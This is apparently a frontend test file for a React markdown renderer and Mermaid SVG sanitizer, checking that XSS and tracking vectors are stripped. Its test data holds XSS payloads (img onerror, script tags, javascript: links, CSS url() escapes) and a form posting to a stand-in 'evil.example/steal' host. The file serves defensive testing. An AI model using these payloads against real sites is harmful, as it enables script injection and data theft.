import { act } from "react";
import { createRoot, type Root } from "react-dom/client";
import { afterEach, beforeEach, describe, expect, it, vi } from "vite-plus/test";

import { sanitizeMarkdownHtml } from "../markdown/sanitizeHtml.ts";
import { loadWordsMarkdown } from "../markdown/wordsBridge.ts";
import { useCockpitStore } from "../state/cockpitStore.ts";
import { MarkdownContent, splitSanitizedHtmlSegments } from "./MarkdownContent.tsx";
import { MermaidDiagram, sanitizeDiagramSvg } from "./MermaidDiagram.tsx";

const XSS_POCS: ReadonlyArray<{ readonly name: string; readonly markdown: string }> = [
  {
    name: "raw div followed by escaped img entity and fenced code block",
    markdown: '<div>x</div>\n&lt;img src=x onerror="window.__pwned=1"&gt;\n\n```js\n1\n```',
  },
  {
    name: "stray closing paragraph followed by escaped img entity and fenced code block",
    markdown: '</p>&lt;img src=x onerror="window.__pwned=1"&gt;\n\n```js\n1\n```',
  },
  {
    name: "forbidden form tag wrapping escaped img entity and fenced code block",
    markdown: '<form>&lt;img src=x onerror="window.__pwned=1"&gt;</form>\n\n```js\n1\n```',
  },
];

async function flushAsyncRender(): Promise<void> {
  await act(async () => {
    await loadWordsMarkdown();
    await Promise.resolve();
    await Promise.resolve();
  });
}

describe("MarkdownContent XSS and link hardening", () => {
  let container: HTMLDivElement;
  let root: Root;

  beforeEach(() => {
    (globalThis as { IS_REACT_ACT_ENVIRONMENT?: boolean }).IS_REACT_ACT_ENVIRONMENT = true;
    delete (window as { __pwned?: unknown }).__pwned;
    container = document.createElement("div");
    document.body.appendChild(container);
    root = createRoot(container);
    useCockpitStore.getState().reset();
  });

  afterEach(() => {
    act(() => {
      root.unmount();
    });
    container.remove();
    delete (window as { __pwned?: unknown }).__pwned;
    useCockpitStore.getState().reset();
    vi.restoreAllMocks();
  });

  it.each(XSS_POCS)("neutralizes stored XSS PoC end-to-end: $name", async (poc) => {
    const words = await loadWordsMarkdown();
    const renderedHtml = words.renderHtml(poc.markdown);
    const sanitized = sanitizeMarkdownHtml(renderedHtml);
    const segments = splitSanitizedHtmlSegments(sanitized);

    for (const segment of segments) {
      if (segment.kind === "html") {
        expect(segment.html.toLowerCase()).not.toContain("<img");
        const checkDoc = new DOMParser().parseFromString(segment.html, "text/html");
        expect(checkDoc.querySelector("img")).toBeNull();
        expect(checkDoc.querySelector("[onerror]")).toBeNull();
      }
    }

    act(() => {
      root.render(<MarkdownContent markdown={poc.markdown} />);
    });
    await flushAsyncRender();

    expect(container.querySelector("img")).toBeNull();
    const allElements = Array.from(container.querySelectorAll("*"));
    for (const el of allElements) {
      for (const attr of Array.from(el.attributes)) {
        expect(attr.name.toLowerCase()).not.toBe("onerror");
      }
    }
    expect((window as { __pwned?: unknown }).__pwned).toBeUndefined();
    expect(container.textContent).toContain('<img src=x onerror="window.__pwned=1">');
  });

  it("strips arbitrary Tailwind classes, drops id attributes, keeps language-* classes, and blocks external images", async () => {
    const markdown = [
      '<div class="fixed inset-0 z-50" id="evil">hi</div>',
      "",
      '<img src="https://evil.example/pixel.png" alt="tracker">',
      "",
      '<img src="/api/assets/tok-1/safe.png" alt="local">',
      "",
      "```ts",
      "const ok = 1;",
      "```",
    ].join("\n");

    act(() => {
      root.render(<MarkdownContent markdown={markdown} />);
    });
    await flushAsyncRender();

    expect(container.querySelector("#evil")).toBeNull();
    expect(container.querySelector(".fixed")).toBeNull();
    expect(container.querySelector(".z-50")).toBeNull();
    expect(container.textContent).toContain("hi");

    const imgs = Array.from(container.querySelectorAll("img"));
    expect(imgs.some((img) => (img.getAttribute("src") ?? "").startsWith("http"))).toBe(false);
    expect(imgs.some((img) => img.getAttribute("src") === "/api/assets/tok-1/safe.png")).toBe(true);

    const sanitizedCode = sanitizeMarkdownHtml('<code class="language-ts fixed">x</code>');
    expect(sanitizedCode).toContain('class="language-ts"');
    expect(sanitizedCode).not.toContain("fixed");
  });

  it("prevents SPA navigation on ignored query links while allowing in-page fragment anchors", async () => {
    const markdown = "[Query](?foo=1) and [Section](#overview)";

    act(() => {
      root.render(<MarkdownContent markdown={markdown} />);
    });
    await flushAsyncRender();

    const anchors = Array.from(container.querySelectorAll("a"));
    const queryAnchor = anchors.find((anchor) => anchor.getAttribute("href") === "?foo=1");
    const hashAnchor = anchors.find((anchor) => anchor.getAttribute("href") === "#overview");
    expect(queryAnchor).toBeDefined();
    expect(hashAnchor).toBeDefined();

    const queryClick = new MouseEvent("click", { bubbles: true, cancelable: true });
    act(() => {
      queryAnchor!.dispatchEvent(queryClick);
    });
    expect(queryClick.defaultPrevented).toBe(true);

    const hashClick = new MouseEvent("click", { bubbles: true, cancelable: true });
    act(() => {
      hashAnchor!.dispatchEvent(hashClick);
    });
    expect(hashClick.defaultPrevented).toBe(false);
  });

  it("renders mermaid fences via lazy MermaidDiagram with Source toggle and safe fallback on invalid diagrams", async () => {
    const markdown = ["```mermaid", "not-a-valid-diagram %%%", "```"].join("\n");

    act(() => {
      root.render(<MarkdownContent markdown={markdown} />);
    });
    await flushAsyncRender();
    await act(async () => {
      await import("pele/lazy");
      for (let step = 0; step < 6; step += 1) {
        await Promise.resolve();
      }
    });

    expect(container.textContent).toContain("mermaid");
    expect(container.textContent).toContain("not-a-valid-diagram %%%");
    const sourceToggle = container.querySelector<HTMLButtonElement>(
      'button[aria-label="Show Mermaid source"]',
    );
    expect(sourceToggle).not.toBeNull();
    act(() => {
      sourceToggle!.click();
    });
    expect(
      container.querySelector<HTMLButtonElement>('button[aria-label="Show rendered diagram"]'),
    ).not.toBeNull();
  });

  it("sanitizeDiagramSvg strips foreignObject, form, unsafe inline styles, and non-local SVG paint/filter URLs while preserving local #fragment references", () => {
    const dirtySvg = [
      '<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink">',
      '<g id="g-url" style="background:url(https://evil.example/x);position:fixed"><rect width="10" height="10" /></g>',
      '<g id="g-imgset" style="background-image:image-set(\'https://evil.example/a.png\' 1x)"></g>',
      '<g id="g-escape" style="background:u\\72 l(https://evil.example/b.png)"></g>',
      '<g id="g-comment" style="background:u/**/rl(https://evil.example/c.png)"></g>',
      '<path id="p-external" fill="url(https://evil.example/p.svg#g)" stroke="url(//evil.example/s.svg#s)" filter="url(https://evil.example/f.svg#f)" mask="url(/other.svg#m)" clip-path="url(data:image/svg+xml,%3Csvg/%3E)" marker-start="url(https://evil.example/a.svg#a)" marker-mid="url(https://evil.example/b.svg#b)" marker-end="url(https://evil.example/c.svg#c)" d="M0 0 L10 10" />',
      '<path id="p-local" fill="url(#grad-1)" stroke="#334455" filter="url(\'#shadow_1\')" mask="url(&quot;#mask-2&quot;)" marker-end="url(#arrow_end)" d="M0 0 L5 5" />',
      '<foreignObject width="100" height="50"><div>injected</div></foreignObject>',
      '<form action="https://evil.example/steal"><input name="tok" /></form>',
      '<use xlink:href="https://evil.example/sprite.svg#x" href="https://evil.example/sprite.svg#y" />',
      '<text x="4" y="12">Safe label</text>',
      "</svg>",
    ].join("");

    const fragment = sanitizeDiagramSvg(dirtySvg);
    const host = document.createElement("div");
    host.appendChild(fragment);

    expect(host.querySelector("svg")).not.toBeNull();
    expect(host.querySelector("rect")).not.toBeNull();
    expect(host.textContent).toContain("Safe label");
    expect(host.querySelector("foreignObject")).toBeNull();
    expect(host.querySelector("form")).toBeNull();
    expect(host.querySelector("input")).toBeNull();
    expect(host.innerHTML).not.toContain("evil.example");
    expect(host.innerHTML).not.toContain("position:fixed");
    expect(host.innerHTML).not.toContain("xlink:href");
    for (const id of ["g-url", "g-imgset", "g-escape", "g-comment"]) {
      expect(host.querySelector(`#${id}`)?.hasAttribute("style")).toBe(false);
    }

    const externalPath = host.querySelector("#p-external")!;
    for (const attr of [
      "fill",
      "stroke",
      "filter",
      "mask",
      "clip-path",
      "marker-start",
      "marker-mid",
      "marker-end",
    ]) {
      expect(externalPath.hasAttribute(attr), `expected ${attr} to be stripped`).toBe(false);
    }

    const localPath = host.querySelector("#p-local")!;
    expect(localPath.getAttribute("fill")).toBe("url(#grad-1)");
    expect(localPath.getAttribute("stroke")).toBe("#334455");
    expect(localPath.getAttribute("filter")).toBe("url('#shadow_1')");
    expect(localPath.getAttribute("mask")).toBe('url("#mask-2")');
    expect(localPath.getAttribute("marker-end")).toBe("url(#arrow_end)");
  });

  it("MermaidDiagram keeps the last valid SVG visible during brief streaming edits and settles errors after 300ms", async () => {
    vi.useFakeTimers();
    await import("pele/lazy").then((pele) => pele.load("flowchart"));

    act(() => {
      root.render(<MermaidDiagram source={"flowchart LR\n  A[Start] --> B[End]"} />);
    });
    await act(async () => {
      for (let step = 0; step < 8; step += 1) {
        await Promise.resolve();
      }
    });

    const diagramHost = container.querySelector<HTMLDivElement>('[data-mermaid-diagram="true"]');
    expect(diagramHost?.querySelector("svg")).not.toBeNull();
    expect(container.querySelector('[role="alert"]')).toBeNull();

    // Transient broken streaming input keeps the previous valid SVG visible without flashing an error.
    act(() => {
      root.render(<MermaidDiagram source="not-a-valid-diagram %%%" />);
    });
    await act(async () => {
      for (let step = 0; step < 8; step += 1) {
        await Promise.resolve();
      }
    });
    expect(diagramHost?.querySelector("svg")).not.toBeNull();
    expect(container.querySelector('[role="alert"]')).toBeNull();

    // After 300ms without recovery, the settled error surfaces.
    act(() => {
      vi.advanceTimersByTime(310);
    });
    expect(container.querySelector('[role="alert"]')?.textContent).toContain(
      "Mermaid render failed",
    );
    vi.useRealTimers();
  });

  it("wraps wide markdown tables in .md-table-scroll while stripping XSS payloads inside table cells", async () => {
    const markdown = [
      "| Col1 | Col2 | Col3 | Col4 | Col5 | Col6 | Col7 | Col8 |",
      "| --- | --- | --- | --- | --- | --- | --- | --- |",
      '| A | <img src="x" onerror="window.__pwned=1"> | &lt;img src=x onerror="window.__pwned=1"&gt; | <script>window.__pwned=1</script> | [bad](javascript:alert(1)) | WideValueSix | WideValueSeven | WideValueEight |',
      "",
      "```ts",
      "const tableCheck = true;",
      "```",
      "",
      "| K | V |",
      "| --- | --- |",
      "| safe | value |",
    ].join("\n");

    act(() => {
      root.render(<MarkdownContent markdown={markdown} />);
    });
    await flushAsyncRender();

    const scrollWrappers = Array.from(container.querySelectorAll(".md-table-scroll"));
    expect(scrollWrappers).toHaveLength(2);
    for (const wrapper of scrollWrappers) {
      expect(wrapper.querySelector("table")).not.toBeNull();
    }

    expect(container.querySelector("img")).toBeNull();
    expect(container.querySelector("script")).toBeNull();
    for (const el of Array.from(container.querySelectorAll("*"))) {
      for (const attr of Array.from(el.attributes)) {
        expect(attr.name.toLowerCase()).not.toBe("onerror");
        if (attr.name.toLowerCase() === "href") {
          expect(attr.value.toLowerCase()).not.toContain("javascript:");
        }
      }
    }
    expect((window as { __pwned?: unknown }).__pwned).toBeUndefined();
    expect(container.textContent).toContain("WideValueEight");
    expect(container.textContent).toContain('<img src=x onerror="window.__pwned=1">');

    // Also verify standalone table without fenced code blocks wraps cleanly and keeps foster-parented XSS neutralized.
    const standalone =
      '<table>&lt;img src=x onerror="window.__pwned=1"&gt;<tr><td>cell</td></tr></table>';
    const sanitizedStandalone = sanitizeMarkdownHtml(standalone);
    const segments = splitSanitizedHtmlSegments(sanitizedStandalone);
    expect(segments).toHaveLength(1);
    const first = segments[0]!;
    expect(first.kind).toBe("html");
    if (first.kind === "html") {
      const checkDoc = new DOMParser().parseFromString(first.html, "text/html");
      expect(checkDoc.querySelector(".md-table-scroll > table")).not.toBeNull();
      expect(checkDoc.querySelector("img")).toBeNull();
      expect(checkDoc.querySelector("[onerror]")).toBeNull();
    }
  });

  it("renders HighlightedCodeBlock with flush obsidian chrome, ghost Copy button, and interactive line-wrap toggle", async () => {
    const markdown = [
      "```ts",
      'const veryLongLine = "abcdefghijklmnopqrstuvwxyz0123456789_abcdefghijklmnopqrstuvwxyz0123456789";',
      "```",
    ].join("\n");

    act(() => {
      root.render(<MarkdownContent markdown={markdown} />);
    });
    await flushAsyncRender();

    const wrapBtn = container.querySelector<HTMLButtonElement>(
      'button[aria-label="Toggle line wrap"]',
    );
    const copyBtn = container.querySelector<HTMLButtonElement>('button[aria-label="Copy code"]');
    expect(wrapBtn).not.toBeNull();
    expect(copyBtn).not.toBeNull();
    expect(wrapBtn?.getAttribute("aria-pressed")).toBe("false");

    const codeContainer = wrapBtn?.closest(".bg-\\[var\\(--surface-code\\)\\]");
    expect(codeContainer).not.toBeNull();
    expect(codeContainer?.innerHTML).not.toContain("border-b");
    expect(codeContainer?.innerHTML).toContain("whitespace-pre");
    expect(codeContainer?.innerHTML).not.toContain("whitespace-pre-wrap");

    act(() => {
      wrapBtn!.click();
    });
    expect(wrapBtn?.getAttribute("aria-pressed")).toBe("true");
    expect(codeContainer?.innerHTML).toContain("whitespace-pre-wrap");
    expect(codeContainer?.innerHTML).toContain("break-words");

    act(() => {
      wrapBtn!.click();
    });
    expect(wrapBtn?.getAttribute("aria-pressed")).toBe("false");
    expect(codeContainer?.innerHTML).not.toContain("whitespace-pre-wrap");
  });
});
